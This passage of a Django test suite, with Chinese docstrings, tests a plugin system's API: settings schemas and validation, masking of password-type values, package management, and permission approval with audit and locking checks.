    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_uninstall_progress')
    def test_get_uninstall_progress(self, mock_progress):
        """卸载进度接口应返回任务状态与进度百分比。"""
        mock_progress.return_value = {'status': 'completed', 'progress': 100}
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/uninstall-progress')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)


class PluginRefactorRegressionTests(BaseTestCase):
    """插件重构回归测试：唯一约束、路由命名与请求级缓存等历史缺陷防线。"""

    def test_setting_definition_key_is_unique_per_plugin_not_global(self):
        """设置 key 仅要求插件内唯一，同插件重复 key 必须被拒绝。"""
        from django.db import IntegrityError, transaction

        plugin_a = self.create_plugin(name='setting-key-a')
        plugin_b = self.create_plugin(name='setting-key-b')
        PluginSettingDefinition.objects.create(plugin=plugin_a, key='shared.key', label='Shared A')
        PluginSettingDefinition.objects.create(plugin=plugin_b, key='shared.key', label='Shared B')

        with self.assertRaises(IntegrityError):
            with transaction.atomic():
                PluginSettingDefinition.objects.create(plugin=plugin_a, key='shared.key', label='Duplicate')

    def test_plugin_app_config_does_not_override_ready_with_noop(self):
        """PluginConfig 不得覆盖 ready 钩子（AppConfig.ready 禁止副作用）。"""
        from src.apps.plugin.apps import PluginConfig

        self.assertNotIn('ready', PluginConfig.__dict__)

    def test_plugin_url_patterns_do_not_keep_duplicate_slash_names(self):
        """路由 name 不得重复，且不得保留历史斜杠变体名。"""
        from src.apps.plugin.urls import urlpatterns

        names = [pattern.name for pattern in urlpatterns if pattern.name]
        self.assertEqual(len(names), len(set(names)))
        self.assertNotIn('plugin-marketplace-slash', names)
        self.assertNotIn('plugin-git-update-check-slash', names)
        self.assertNotIn('plugin-git-upgrade-slash', names)
        self.assertNotIn('plugin-agreements-accept-slash', names)

    def test_plugin_optional_slash_routes_remain_compatible(self):
        """带尾斜杠的可选斜杠路由仍应解析到同一路由名。"""
        from django.urls import resolve

        self.assertEqual(
            resolve('/api/plugins/test-plugin/git/update-check/').url_name,
            'plugin-git-update-check',
        )

    def test_reject_unknown_fields_mixin_is_reused_by_query_serializers(self):
        """查询序列化器应复用拒绝未知字段的 mixin。"""
        from src.apps.plugin.serializers import PluginLogsQuerySerializer

        logs = PluginLogsQuerySerializer(data={'limit': 10, 'offset': 1})

        self.assertFalse(logs.is_valid())
        self.assertIn('未知查询参数', str(logs.errors))

    def test_user_permission_checks_are_cached_per_request(self):
        """同一请求内用户与权限检查应只执行一次（请求级缓存）。"""
        from src.apps.plugin.api import plugin_api

        request = type('Request', (), {})()
        with patch('src.apps.plugin.api.plugin_api.get_user_id_from_request', return_value=self.admin_user.id), \
                patch('src.apps.plugin.api.plugin_api.get_user_by_id', return_value=self.admin_user) as get_user, \
                patch('src.apps.plugin.api.plugin_api.authz.check_user_permission', return_value=True) as check_permission:
            self.assertTrue(plugin_api._user_has_permission(request, 'managePlugins'))
            self.assertTrue(plugin_api._user_has_permission(request, 'managePlugins'))

        get_user.assert_called_once_with(self.admin_user.id)
        check_permission.assert_called_once_with(self.admin_user, 'managePlugins')

    def test_plugin_response_helper_preserves_structured_operation_error(self):
        """operation_error 响应助手应保留结构化的操作错误信息。"""
        from src.apps.plugin.api import responses

        response = responses.operation_error(
            'plugin-a',
            'custom-route',
            RuntimeError('route exploded'),
            status=503,
            route='boom',
        )

        self.assertEqual(response.status_code, 503)
        self.assertEqual(response.data['status'], 0)
        self.assertEqual(response.data['data']['error']['plugin_id'], 'plugin-a')
        self.assertEqual(response.data['data']['error']['operation'], 'custom-route')
        self.assertEqual(response.data['data']['error']['route'], 'boom')


class PluginConfigTests(BaseTestCase):
    """插件事件、前端组件、配置入口与设置 schema 接口测试。"""

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.event_bus.get_all_events')
    def test_get_available_events(self, mock_events):
        """事件列表接口应返回事件总线的可用事件。"""
        mock_events.return_value = {'event1': '描述1'}
        self.auth_client()
        resp = self.client.get('/api/plugins/events')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_frontend_components_for_menu')
    def test_get_frontend_components(self, mock_components):
        """前端组件列表接口应返回组件清单。"""
        mock_components.return_value = []
        self.auth_client()
        resp = self.client.get('/api/plugins/components')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_frontend_components_by_type')
    def test_get_frontend_components_for_app_bar(self, mock_components):
        """placement=app_bar 应按类型查询顶栏组件。"""
        mock_components.return_value = [{'plugin_id': 'agent-core', 'component_type': 'app_bar'}]
        self.auth_client()
        resp = self.client.get('/api/plugins/components?placement=app_bar')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data'][0]['plugin_id'], 'agent-core')
        mock_components.assert_called_once_with('app_bar')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_frontend_components_by_type')
    def test_get_frontend_components_for_global(self, mock_components):
        """placement=global 应按类型查询全局组件。"""
        mock_components.return_value = [{'plugin_id': 'agent-core', 'component_type': 'global'}]
        self.auth_client()
        resp = self.client.get('/api/plugins/components?placement=global')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data'][0]['component_type'], 'global')
        mock_components.assert_called_once_with('global')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_frontend_components_by_type')
    def test_get_frontend_components_for_audit_tab(self, mock_components):
        """placement=audit_tab 应按类型查询审计页签组件。"""
        mock_components.return_value = [{'plugin_id': 'agent-core', 'component_type': 'audit_tab'}]
        self.auth_client()
        resp = self.client.get('/api/plugins/components?placement=audit_tab')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data'][0]['component_type'], 'audit_tab')
        mock_components.assert_called_once_with('audit_tab')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_frontend_components_by_type')
    def test_get_frontend_components_for_page_catalog(self, mock_components):
        """placement=page 应返回插件页面组件目录及路由信息。"""
        mock_components.return_value = [{
            'plugin_id': 'sample-plugin',
            'component_name': 'SamplePrivatePage',
            'component_type': 'page',
            'route_path': '/plugins/sample-plugin/projects/:projectId/editor',
        }]
        self.auth_client()
        resp = self.client.get('/api/plugins/components?placement=page')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data'][0]['component_name'], 'SamplePrivatePage')
        mock_components.assert_called_once_with('page')

    @patch('src.apps.plugin.api.plugin_api._user_has_permission')
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_config_entries_for_enabled_plugins')
    def test_get_config_entries_filters_by_user_permission(self, mock_entries, mock_has_permission):
        """配置入口列表应按用户权限过滤不可见的入口。"""
        mock_entries.return_value = [
            {
                'plugin_id': 'visible-plugin',
                'component_name': 'Config',
                'entry_file': 'Config.vue',
                'title': 'Visible',
                'required_permission': 'changeSettings',
            },
            {
                'plugin_id': 'hidden-plugin',
                'component_name': 'Config',
                'entry_file': 'Config.vue',
                'title': 'Hidden',
                'required_permission': 'plugin.hidden.configure',
            },
        ]
        mock_has_permission.side_effect = lambda req, perm: perm == 'changeSettings'
        self.auth_client()
        resp = self.client.get('/api/plugins/config-entries')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()['data']
        self.assertEqual(len(data), 1)
        self.assertEqual(data[0]['plugin_id'], 'visible-plugin')

    def test_get_permissions_info(self):
        """插件权限信息接口应返回权限清单。"""
        self.auth_client()
        resp = self.client.get('/api/plugins/permissions')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    def test_get_permission_risks(self):
        """插件权限风险等级接口应返回风险清单。"""
        self.auth_client()
        resp = self.client.get('/api/plugins/permission-risks')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_frontend_components')
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_plugin_info')
    def test_get_plugin_frontend(self, mock_info, mock_components):
        """插件前端接口应返回组件入口、依赖、样式与脚本清单。"""
        mock_info.return_value = {'id': 'test-plugin', 'name': 'Test'}
        mock_components.return_value = {
            'test-plugin': [
                {
                    'component_name': 'TestPage',
                    'component_type': 'page',
                    'entry_file': 'TestPage.vue',
                    'frontend_dependencies': ['viewerjs'],
                    'styles': ['TestPage.css'],
                    'scripts': [],
                },
            ],
        }
        plugin = self.create_plugin(name='test-plugin', status='enabled')
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{plugin.name}/frontend')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data'][0]['plugin_id'], 'test-plugin')
        self.assertEqual(data['data'][0]['plugin_name'], 'Test')
        self.assertEqual(data['data'][0]['frontend_dependencies'], ['viewerjs'])
        self.assertEqual(data['data'][0]['styles'], ['TestPage.css'])
        self.assertEqual(data['data'][0]['scripts'], [])

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.get_plugin_info')
    def test_get_plugin_frontend_requires_enabled_db_plugin(self, mock_info):
        """数据库中不存在或未启用的插件不得返回前端资源。"""
        mock_info.return_value = {'id': 'missing-db-plugin', 'name': 'Missing'}
        self.auth_client()
        resp = self.client.get('/api/plugins/missing-db-plugin/frontend')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(self._get_message_text(data), '插件不可用')

    def test_plugin_settings_appear_in_setting_schema_and_values(self):
        """启用插件的设置应出现在系统设置 schema 与值中，并合成插件配置导航组。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(
            name='schema-plugin',
            status='enabled',
            manifest={'id': 'schema-plugin', 'name': 'Schema Plugin', 'version': '1.0.0'},
        )
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.schema-plugin.enabled',
            label='启用插件',
            default_value=True,
            data_type='bool',
            ui={'component': 'switch'},
            active=True,
        )
        Settings.objects.create(key='plugin.schema-plugin.enabled', value='true')
        self.auth_client()
        schema_resp = self.client.get('/api/settings/schema')
        values_resp = self.client.get('/api/settings/')
        self.assertEqual(schema_resp.status_code, 200)
        self.assertEqual(values_resp.status_code, 200)
        schema = schema_resp.json()['data']
        values = values_resp.json()['data']
        # schema 契约为 {sections, navigation}：插件段在 sections 内，
        # 并由后端合成"插件配置"导航组（段标题取插件显示名）
        self.assertIn('sections', schema)
        self.assertIn('plugin.schema-plugin', schema['sections'])
        self.assertEqual(
            schema['sections']['plugin.schema-plugin']['enabled']['plugin_name'],
            'Schema Plugin',
        )
        plugin_nav_group = next(
            (group for group in schema.get('navigation', []) if group.get('key') == 'plugin_configs'),
            None,
        )
        self.assertIsNotNone(plugin_nav_group)
        self.assertIn(
            'plugin.schema-plugin',
            [section['key'] for section in plugin_nav_group['sections']],
        )
        self.assertTrue(values['plugin.schema-plugin']['enabled'])

    def test_plugin_setting_schema_resolves_dynamic_options_source(self):
        """设置 schema 应通过插件 API 解析动态选项并标记不可用项。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(
            name='options-plugin',
            status='enabled',
            manifest={'id': 'options-plugin', 'name': 'Options Plugin', 'version': '1.0.0'},
        )
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.options-plugin.provider',
            label='服务商',
            default_value='traditional',
            data_type='str',
            ui={
                'component': 'select',
                'options_source': {
                    'type': 'plugin_api',
                    'plugin_id': 'options-plugin',
                    'api': 'list_providers',
                    'value_field': 'id',
                    'title_field': 'name',
                    'label_template': '{name} ({id})',
                },
            },
            active=True,
        )
        Settings.objects.create(key='plugin.options-plugin.provider', value='traditional')
        runtime_plugin = MagicMock()
        runtime_plugin.plugin_id = 'options-plugin'
        runtime_context = MagicMock()
        runtime_context.sandbox_disabled = True
        registry = PluginRegistry()
        registry.register_plugin(runtime_plugin, runtime_context)
        registry.register_plugin_api(
            'options-plugin',
            'list_providers',
            lambda: [
                {'id': 'traditional', 'name': '传统图形验证码', 'enabled': True, 'configured': True},
                {'id': 'turnstile', 'name': 'Cloudflare Turnstile', 'enabled': False, 'configured': False},
            ],
        )

        self.auth_client()
        resp = self.client.get('/api/settings/schema')

        self.assertEqual(resp.status_code, 200)
        provider_schema = resp.json()['data']['sections']['plugin.options-plugin']['provider']
        self.assertEqual(provider_schema['ui']['component'], 'select')
        self.assertEqual(provider_schema['ui']['options'][0]['title'], '传统图形验证码 (traditional)')
        self.assertEqual(provider_schema['ui']['options'][0]['value'], 'traditional')
        self.assertTrue(provider_schema['ui']['options'][1]['disabled'])

    def test_sync_manifest_to_db_updates_plugin_setting_schema(self):
        """manifest 变更后重新同步应更新插件设置的 UI 声明。"""
        from src.apps.plugin.core.manager import PluginManager

        manager = PluginManager()
        initial_manifest = {
            'id': 'schema-refresh-plugin',
            'name': 'Schema Refresh Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('setting.define'),
            'settings': [{
                'key': 'provider',
                'label': '服务商',
                'type': 'str',
                'default': 'legacy',
                'ui': {'component': 'text', 'order': 10},
            }],
        }
        updated_manifest = {
            **initial_manifest,
            'settings': [{
                'key': 'provider',
                'label': '服务商',
                'type': 'str',
                'default': 'legacy',
                'ui': {
                    'component': 'select',
                    'order': 10,
                    'options': [{'title': '传统图形验证码', 'value': 'traditional'}],
                },
            }],
        }

        plugin = manager._sync_manifest_to_db(initial_manifest, 'schema-refresh-plugin')
        plugin.status = 'enabled'
        plugin.approved_permissions = ['setting.define']
        plugin.save(update_fields=['status', 'approved_permissions'])
        self.assertEqual(
            PluginSettingDefinition.objects.get(key='plugin.schema-refresh-plugin.provider').ui['component'],
            'text',
        )

        manager._sync_manifest_to_db(updated_manifest, 'schema-refresh-plugin')

        setting_def = PluginSettingDefinition.objects.get(key='plugin.schema-refresh-plugin.provider')
        self.assertEqual(setting_def.ui['component'], 'select')
        self.assertEqual(setting_def.ui['options'][0]['value'], 'traditional')

    def test_disabled_plugin_settings_are_hidden_and_not_editable(self):
        """禁用插件的设置不得出现在 schema/值中，提交修改也不得生效。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(name='disabled-schema-plugin', status='disabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.disabled-schema-plugin.enabled',
            label='启用插件',
            default_value=True,
            data_type='bool',
            ui={'component': 'switch'},
            active=True,
        )
        Settings.objects.create(key='plugin.disabled-schema-plugin.enabled', value='true')
        self.auth_client()

        schema_resp = self.client.get('/api/settings/schema')
        values_resp = self.client.get('/api/settings/')

        self.assertEqual(schema_resp.status_code, 200)
        self.assertEqual(values_resp.status_code, 200)
        self.assertNotIn('plugin.disabled-schema-plugin', schema_resp.json()['data'])
        self.assertNotIn('plugin.disabled-schema-plugin', values_resp.json()['data'])

        edit_resp = self.client.put('/api/settings/', data={
            'plugin.disabled-schema-plugin': {'enabled': False},
        }, format='json')

        self.assertEqual(edit_resp.status_code, 200)
        self.assertEqual(
            Settings.objects.get(key='plugin.disabled-schema-plugin.enabled').value,
            'true',
        )

    def test_edit_plugin_setting_updates_namespaced_value(self):
        """按命名空间提交插件设置应更新对应 Settings 值。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(name='edit-plugin', status='enabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.edit-plugin.threshold',
            label='阈值',
            default_value=3,
            data_type='int',
            active=True,
        )
        Settings.objects.create(key='plugin.edit-plugin.threshold', value='3')
        self.auth_client()
        resp = self.client.put('/api/settings/', data={
            'plugin.edit-plugin': {'threshold': 9},
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(
            Settings.objects.get(key='plugin.edit-plugin.threshold').value,
            '9',
        )

    def test_plugin_setting_validation_source_rejects_before_persisting(self):
        """validation_source 校验不通过时不得落库，通过后才写入。"""
        from src.apps.setting.models import Settings

        plugin = self.create_plugin(
            name='validated-settings-plugin',
            status='enabled',
            manifest={
                'id': 'validated-settings-plugin',
                'name': 'Validated Settings Plugin',
                'version': '1.0.0',
            },
        )
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.validated-settings-plugin.threshold',
            label='阈值',
            default_value=3,
            data_type='int',
            ui={
                'component': 'number',
                'validation_source': {
                    'plugin_id': 'validated-settings-plugin',
                    'api': 'settings.validate',
                },
            },
            active=True,
        )
        Settings.objects.create(
            key='plugin.validated-settings-plugin.threshold',
            value='3',
        )
        runtime_plugin = MagicMock()
        runtime_plugin.plugin_id = 'validated-settings-plugin'
        runtime_context = MagicMock()
        runtime_context.sandbox_disabled = True
        registry = PluginRegistry()
        registry.register_plugin(runtime_plugin, runtime_context)
        calls = []

        def validate(payload):
            """插件侧校验桩：阈值超过 10 时拒绝，并记录每次调用载荷。"""
            calls.append(payload)
            if payload['values']['threshold'] > 10:
                raise ValueError('threshold is too large')
            return {'valid': True}

        registry.register_plugin_api(
            'validated-settings-plugin',
            'settings.validate',
            validate,
        )
        self.auth_client()

        rejected = self.client.put('/api/settings/', data={
            'plugin.validated-settings-plugin': {'threshold': 11},
        }, format='json')
        accepted = self.client.put('/api/settings/', data={
            'plugin.validated-settings-plugin': {'threshold': 9},
        }, format='json')

        self.assertEqual(rejected.status_code, 200)
        self.assertNotEqual(rejected.json().get('code'), 0)
        self.assertEqual(accepted.status_code, 200)
        self.assertEqual(
            Settings.objects.get(
                key='plugin.validated-settings-plugin.threshold'
            ).value,
            '9',
        )
        self.assertEqual([call['values']['threshold'] for call in calls], [11, 9])

    def test_get_plugin_config_returns_entry_schema_and_values(self):
        """插件配置接口应返回自定义页入口、设置 schema 与当前值。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(name='config-plugin', status='enabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.config-plugin.enabled',
            label='启用插件',
            default_value=True,
            data_type='bool',
            active=True,
        )
        Settings.objects.create(key='plugin.config-plugin.enabled', value='true')
        plugin_manager.registry.register_config_entry(
            'config-plugin',
            'ConfigPage',
            'ConfigPage.vue',
            title='配置页',
        )

        self.auth_client()
        resp = self.client.get('/api/plugins/config-plugin/config')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()['data']
        self.assertTrue(data['has_custom_page'])
        self.assertEqual(data['entry']['entry_file'], 'ConfigPage.vue')
        self.assertTrue(data['values']['enabled'])
        self.assertIn('enabled', data['schema'])

    def test_get_plugin_config_without_custom_entry_returns_schema_and_values(self):
        """无自定义配置页时接口应返回 schema 与值，password 字段值必须脱敏。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(name='settings-only-plugin', status='enabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.settings-only-plugin.webhook_url',
            label='Webhook',
            default_value='',
            data_type='str',
            ui={'component': 'password'},
            active=True,
        )
        Settings.objects.create(key='plugin.settings-only-plugin.webhook_url', value='https://example.com/hook')

        self.auth_client()
        resp = self.client.get('/api/plugins/settings-only-plugin/config')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()['data']
        self.assertFalse(data['has_custom_page'])
        self.assertIsNone(data['entry'])
        self.assertEqual(data['schema']['webhook_url']['ui']['component'], 'password')
        self.assertNotEqual(data['values']['webhook_url'], 'https://example.com/hook')
        self.assertIn('****', data['values']['webhook_url'])

    def test_get_plugin_config_masks_mentioned_mobile_list_password_field(self):
        """password 组件字段（如提及手机号列表）的值不得明文回传。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(name='wecom-config-plugin', status='enabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.wecom-config-plugin.mentioned_mobile_list',
            label='提及手机号',
            default_value='',
            data_type='str',
            ui={'component': 'password'},
            active=True,
        )
        Settings.objects.create(
            key='plugin.wecom-config-plugin.mentioned_mobile_list',
            value='13800138000,13900139000',
        )

        self.auth_client()
        resp = self.client.get('/api/plugins/wecom-config-plugin/config')

        self.assertEqual(resp.status_code, 200)
        data = resp.json()['data']
        self.assertEqual(data['schema']['mentioned_mobile_list']['ui']['component'], 'password')
        self.assertNotIn('13800138000', data['values']['mentioned_mobile_list'])
        self.assertIn('****', data['values']['mentioned_mobile_list'])

    def test_update_plugin_config_updates_only_plugin_namespace(self):
        """插件配置更新只允许修改本插件命名空间，未声明路径应被忽略。"""
        from src.apps.setting.models import Settings
        plugin = self.create_plugin(name='config-edit-plugin', status='enabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.config-edit-plugin.enabled',
            label='启用插件',
            default_value=True,
            data_type='bool',
            active=True,
        )
        Settings.objects.create(key='plugin.config-edit-plugin.enabled', value='true')

        self.auth_client()
        resp = self.client.put('/api/plugins/config-edit-plugin/config', {
            'values': {
                'enabled': False,
                'base.undeclared_path': 'ignored',
            }
        }, format='json')

        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json()['data']['changed'], ['plugin.config-edit-plugin.enabled'])
        self.assertEqual(Settings.objects.get(key='plugin.config-edit-plugin.enabled').value, 'false')

    def test_update_plugin_config_rejects_invalid_type(self):
        """与声明类型不符的配置值应被 400 拒绝。"""
        plugin = self.create_plugin(name='config-invalid-plugin', status='enabled')
        PluginSettingDefinition.objects.create(
            plugin=plugin,
            key='plugin.config-invalid-plugin.threshold',
            label='阈值',
            default_value=3,
            data_type='int',
            active=True,
        )

        self.auth_client()
        resp = self.client.put('/api/plugins/config-invalid-plugin/config', {
            'values': {'threshold': 'not-int'}
        }, format='json')

        self.assertEqual(resp.status_code, 400)
        self.assertEqual(resp.json()['status'], 0)


class PluginPackageTests(BaseTestCase):
    """插件依赖包管理接口测试：列表、安装与卸载。"""

    def setUp(self):
        """准备一个启用状态的测试插件。"""
        super().setUp()
        self.plugin = self.create_plugin(name='pkg-plugin', status='enabled')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.list_packages')
    def test_list_packages(self, mock_list):
        """依赖包列表接口应返回已安装包清单。"""
        mock_list.return_value = ['requests', 'urllib3']
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/packages')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.install_package')
    def test_install_package(self, mock_install):
        """依赖包安装接口应成功调用安装流程。"""
        mock_install.return_value = {'success': True, 'message': 'ok'}
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/packages/install', {
            'package': 'requests',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.uninstall_package')
    def test_uninstall_package(self, mock_uninstall):
        """依赖包卸载接口应成功调用卸载流程。"""
        mock_uninstall.return_value = {'success': True, 'message': 'ok'}
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/packages/uninstall', {
            'package': 'requests',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)


class PluginPermissionTests(BaseTestCase):
    """插件权限审批接口测试：审批落库、审计边界、行锁与声明校验。"""

    def setUp(self):
        """准备带必选与可选权限声明的测试插件。"""
        super().setUp()
        self.plugin = self.create_plugin(
            name='perm-plugin',
            permissions=['network.access', 'node.info'],
            manifest={
                'id': 'perm-plugin',
                'name': 'Permission Plugin',
                'version': '1.0.0',
                'permissions': [
                    perm_decl('network.access'),
                    perm_decl('node.info', required=False),
                ],
            },
        )

    def test_approve_permissions(self):
        """审批通过的权限应持久化到插件记录。"""
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': ['network.access'],
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.approved_permissions, ['network.access'])

    def test_approve_many_permissions_writes_bounded_audit(self):
        """批量审批 240 项权限时审计内容必须保持有界并含摘要信息。"""
        from src.apps.audit.models import Audit

        permissions = [f'data:AuditModel{index:03d}:update' for index in range(240)]
        self.plugin.permissions = permissions
        self.plugin.manifest = {
            'id': self.plugin.name,
            'name': 'Permission Plugin',
            'version': '1.0.0',
            'permissions': perm_decls(*permissions),
        }
        self.plugin.save(update_fields=['permissions', 'manifest'])

        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': permissions,
        }, format='json')

        self.assertEqual(resp.status_code, 200)
        audit = Audit.objects.filter(action='审批插件权限').latest('id')
        self.assertLessEqual(len(audit.content), 4096)
        self.assertIn('审批权限总数: 240', audit.content)
        self.assertIn('新增(240)', audit.content)
        self.assertIn('最终集合SHA256:', audit.content)

    def test_approve_permissions_locks_row_inside_transaction(self):
        """权限审批应在事务内对插件行加锁，防止并发审批竞争。"""
        from django.db import transaction

        self.auth_client()
        with patch('django.db.transaction.atomic', wraps=transaction.atomic) as mock_atomic, \
             patch.object(Plugin.objects, 'select_for_update', wraps=Plugin.objects.select_for_update) as mock_lock:
            resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
                'approved_permissions': ['network.access'],
            }, format='json')

        self.assertEqual(resp.status_code, 200)
        self.assertGreaterEqual(mock_atomic.call_count, 1)
        mock_lock.assert_called_once()

    def test_approve_permissions_rejects_undeclared_permissions(self):
        """审批未声明的权限应被 400 拒绝且不落库。"""
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': ['command.execute', 'node.info'],
        }, format='json')
        self.assertEqual(resp.status_code, 400)
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.approved_permissions, [])

    def test_approve_permissions_requires_required_permissions_in_enable_flow(self):
        """require_required 流程下必选权限缺失应被拒绝。"""
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': ['node.info'],
            'require_required': True,
        }, format='json')
        self.assertEqual(resp.status_code, 400)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_REQUIRED_PERMISSION_LOCKED')
        self.assertEqual(data['data']['unapproved_permissions'], ['network.access'])
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.approved_permissions, [])

    def test_approve_permissions_keeps_required_permissions_for_enabled_plugin(self):
        """已启用插件不得通过审批流程移除必选权限。"""
        self.plugin.status = 'enabled'
        self.plugin.approved_permissions = ['network.access', 'node.info']
        self.plugin.save(update_fields=['status', 'approved_permissions'])
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': ['node.info'],
        }, format='json')
        self.assertEqual(resp.status_code, 400)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['code'], 'PLUGIN_REQUIRED_PERMISSION_LOCKED')
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.approved_permissions, ['network.access', 'node.info'])

    def test_approve_permissions_accepts_declared_scoped_plugin_wildcard(self):
        """已声明的 scoped 插件调用通配权限应允许审批。"""
        self.plugin.manifest = {
            'id': self.plugin.name,
            'name': 'Permission Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('plugin.api', 'plugin.api:provider-registry.*'),
        }
        self.plugin.permissions = ['plugin.api', 'plugin.api:provider-registry.*']
        self.plugin.save(update_fields=['manifest', 'permissions'])

        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': ['plugin.api', 'plugin.api:provider-registry.*'],
            'require_required': True,
        }, format='json')

        self.assertEqual(resp.status_code, 200)
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.approved_permissions, ['plugin.api', 'plugin.api:provider-registry.*'])

    def test_approve_permissions_rejects_undeclared_scoped_plugin_exact_permission(self):
        """未声明的 scoped 精确权限不得借通配声明蒙混审批。"""
        self.plugin.manifest = {
            'id': self.plugin.name,
            'name': 'Permission Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('plugin.api', 'plugin.api:provider-registry.*'),
        }
        self.plugin.permissions = ['plugin.api', 'plugin.api:provider-registry.*']
        self.plugin.save(update_fields=['manifest', 'permissions'])

        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/permissions/approve', {
            'approved_permissions': ['plugin.api', 'plugin.api:provider-registry.register_provider'],
        }, format='json')

        self.assertEqual(resp.status_code, 400)
        self.plugin.refresh_from_db()
        self.assertEqual(self.plugin.approved_permissions, [])

    def test_plugin_secret_actor_fields_are_user_foreign_keys(self):
        """PluginSecret 的操作者字段必须是指向 User 的外键。"""
        from src.apps.plugin.models import PluginSecret
        from src.apps.user_manager.models import User

        created_by = PluginSecret._meta.get_field('created_by')
        updated_by = PluginSecret._meta.get_field('updated_by')

        self.assertIs(created_by.remote_field.model, User)
        self.assertIs(updated_by.remote_field.model, User)
        self.assertEqual(created_by.column, 'created_by_id')
        self.assertEqual(updated_by.column, 'updated_by_id')


class PluginProxyTests(BaseTestCase):
    """插件节点/分组/命令/分发代理接口测试：转发、权限与参数校验。"""

    def setUp(self):
        """准备一个启用状态的代理测试插件。"""
        super().setUp()
        self.plugin = self.create_plugin(name='proxy-plugin', status='enabled')

    def _mock_plugin(self, method_name, return_value):
        """构造指定方法返回固定值的 mock 插件对象（测试辅助）。"""
        mock_plugin = MagicMock()
        getattr(mock_plugin, method_name).return_value = return_value
        return mock_plugin

